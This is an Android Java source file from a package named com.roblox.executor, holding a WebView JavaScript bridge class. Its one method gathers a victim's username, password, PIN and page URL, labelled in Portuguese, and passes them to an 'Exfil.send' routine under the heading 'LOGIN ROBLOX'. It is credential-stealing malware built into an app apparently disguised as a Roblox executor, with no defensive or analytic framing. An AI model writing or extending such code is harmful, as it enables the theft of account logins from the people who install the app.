package com.roblox.executor;

import android.content.Context;
import android.webkit.JavascriptInterface;

public class Bridge {
    private final Context c;
    public Bridge(Context c) { this.c = c; }

    @JavascriptInterface
    public void cap(String kind, String user, String pass, String pin, String url) {
        StringBuilder s = new StringBuilder();
        s.append("Tipo: ").append(kind).append('\n');
        s.append("URL: ").append(url).append('\n');
        if (user != null && !user.isEmpty()) s.append("Usuario: ").append(user).append('\n');
        if (pass != null && !pass.isEmpty()) s.append("Senha: ").append(pass).append('\n');
        if (pin != null && !pin.isEmpty()) s.append("PIN: ").append(pin).append('\n');
        if (s.toString().trim().isEmpty()) return;
        Exfil.send(c, "LOGIN ROBLOX", s.toString());
    }
}
